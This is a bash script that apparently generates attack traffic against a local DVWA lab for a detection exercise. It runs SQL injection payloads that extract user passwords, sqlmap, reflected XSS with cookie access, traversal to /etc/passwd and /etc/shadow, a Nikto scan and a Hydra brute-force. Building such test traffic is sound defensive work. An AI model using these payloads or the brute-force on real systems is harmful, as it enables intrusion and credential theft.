#!/usr/bin/env bash
# simulate_attacks.sh — Execute web attack types against DVWA.
#
# Run build_baseline.py FIRST to capture normal traffic, then run this
# script while tshark is capturing — then run deviation_analysis.py.
#
# Attacks:
#   1. SQL Injection (manual curl + automated sqlmap)
#   2. XSS (reflected, via curl)
#   3. Directory traversal (manual + Nikto)
#   4. Brute-force login (Hydra against web form)
#
# Usage: bash simulate_attacks.sh [target_url]

set -euo pipefail

TARGET="${1:-http://localhost:8080}"
COOKIES_FILE="/tmp/dvwa_cookies.txt"
OUT_DIR="$(cd "$(dirname "$0")/.." && pwd)/reports"
mkdir -p "$OUT_DIR"

echo "================================================================"
echo "  Web Attack Simulation — target: $TARGET"
echo "  DVWA security level must be set to LOW via /security.php"
echo "================================================================"
echo ""

# ── Get session cookie ────────────────────────────────────────────────────────
echo "[*] Authenticating to DVWA..."
curl -s -c "$COOKIES_FILE" "$TARGET/login.php" > /dev/null
CSRF=$(curl -s -c "$COOKIES_FILE" -b "$COOKIES_FILE" "$TARGET/login.php" \
       | grep -oP 'user_token.*?value="\K[^"]+' | head -1)
curl -s -c "$COOKIES_FILE" -b "$COOKIES_FILE" \
  -d "username=admin&password=password&Login=Login&user_token=${CSRF}" \
  "$TARGET/login.php" > /dev/null
echo "    [+] Session established"

# ── ATTACK 1: SQL Injection (manual) ────────────────────────────────────────
echo ""
echo "─── ATTACK 1: SQL Injection ───────────────────────────────────"

# Classic single-quote test
echo "[*] Testing single-quote injection..."
curl -s -b "$COOKIES_FILE" \
  "$TARGET/vulnerabilities/sqli/?id=%27&Submit=Submit" > /dev/null
echo "    Payload: id='"

# UNION-based extraction
echo "[*] UNION-based column extraction..."
curl -s -b "$COOKIES_FILE" \
  "$TARGET/vulnerabilities/sqli/?id=1%27+UNION+SELECT+user%28%29%2Cpassword+FROM+users--+-&Submit=Submit" \
  > "$OUT_DIR/sqli_union_result.html"
echo "    Payload: 1' UNION SELECT user(),password FROM users-- -"

# Boolean-based blind
echo "[*] Boolean-based blind SQLi..."
curl -s -b "$COOKIES_FILE" \
  "$TARGET/vulnerabilities/sqli/?id=1%27+AND+1%3D1--+-&Submit=Submit" > /dev/null
curl -s -b "$COOKIES_FILE" \
  "$TARGET/vulnerabilities/sqli/?id=1%27+AND+1%3D2--+-&Submit=Submit" > /dev/null
echo "    Payloads: 1'AND 1=1-- - / 1'AND 1=2-- -"

# ── ATTACK 2: Automated SQL Injection with sqlmap ─────────────────────────────
echo ""
echo "─── ATTACK 2: Automated SQLi with sqlmap ─────────────────────"
SQLMAP_COOKIES=$(cat "$COOKIES_FILE" | grep -P '\t[^\t]+$' | \
  awk '{printf "%s=%s; ", $(NF-1), $NF}' | sed 's/; $//')

echo "[*] Running sqlmap (--level=1, --risk=1 for minimal noise)..."
sqlmap -u "$TARGET/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="$SQLMAP_COOKIES" \
  --dbms=mysql \
  --level=1 --risk=1 \
  --batch \
  --output-dir="$OUT_DIR/sqlmap" \
  2>&1 | tail -5
echo "    [+] Results in $OUT_DIR/sqlmap/"

# ── ATTACK 3: XSS (Reflected) ────────────────────────────────────────────────
echo ""
echo "─── ATTACK 3: Reflected XSS ────────────────────────────────────"

XSS_PAYLOADS=(
  "<script>alert(1)</script>"
  "<img src=x onerror=alert('XSS')>"
  "javascript:alert(document.cookie)"
  "<svg/onload=alert(1)>"
  "%3Cscript%3Ealert%281%29%3C%2Fscript%3E"   # URL-encoded variant
)

for payload in "${XSS_PAYLOADS[@]}"; do
  echo "[*] XSS payload: $payload"
  curl -s -b "$COOKIES_FILE" \
    "$TARGET/vulnerabilities/xss_r/?name=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$payload'))")" \
    > /dev/null
  sleep 0.3
done

# ── ATTACK 4: Directory Traversal ────────────────────────────────────────────
echo ""
echo "─── ATTACK 4: Directory Traversal ──────────────────────────────"

TRAVERSAL_PATHS=(
  "../../../../../../etc/passwd"
  "../../../../../../etc/shadow"
  "../../../../../../etc/hosts"
  "../../../../../../proc/version"
  "%2e%2e%2f%2e%2e%2fetc%2fpasswd"   # URL double-encoded
  "....//....//etc/passwd"            # double-dot variant
)

for path in "${TRAVERSAL_PATHS[@]}"; do
  echo "[*] Traversal: $path"
  curl -s -b "$COOKIES_FILE" \
    "$TARGET/vulnerabilities/fi/?page=$path" > /dev/null
  sleep 0.2
done

# ── ATTACK 5: Nikto Web Scanner ──────────────────────────────────────────────
echo ""
echo "─── ATTACK 5: Nikto Web Scan ───────────────────────────────────"
echo "[*] Running Nikto (generates high-entropy URI traffic)..."
nikto -h "$TARGET" \
  -output "$OUT_DIR/nikto_scan.txt" \
  -Format txt \
  -Tuning 1234 \
  -no404 \
  2>&1 | tail -10
echo "    [+] Results in $OUT_DIR/nikto_scan.txt"

# ── ATTACK 6: Brute-force Login (Hydra) ─────────────────────────────────────
echo ""
echo "─── ATTACK 6: Brute-force Login (Hydra) ───────────────────────"
TARGET_HOST=$(echo "$TARGET" | sed 's|http://||' | cut -d: -f1)
TARGET_PORT=$(echo "$TARGET" | sed 's|http://[^:]*:||' | cut -d/ -f1)
TARGET_PORT="${TARGET_PORT:-80}"

echo "[*] Running Hydra HTTP form brute-force..."
hydra -l admin \
  -P /usr/share/wordlists/rockyou.txt \
  "$TARGET_HOST" \
  http-post-form "/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" \
  -t 4 \
  -V \
  -f \
  -s "$TARGET_PORT" \
  -o "$OUT_DIR/hydra_results.txt" \
  2>&1 | head -30
echo "    [+] Results in $OUT_DIR/hydra_results.txt"

echo ""
echo "================================================================"
echo "  Attack simulation complete."
echo ""
echo "  Now run deviation analysis:"
echo "  python3 scripts/deviation_analysis.py \\"
echo "    --baseline baseline_stats.json \\"
echo "    --attack-csv attack_traffic.csv \\"
echo "    --output-md reports/web_attack_analysis.md"
echo "================================================================"
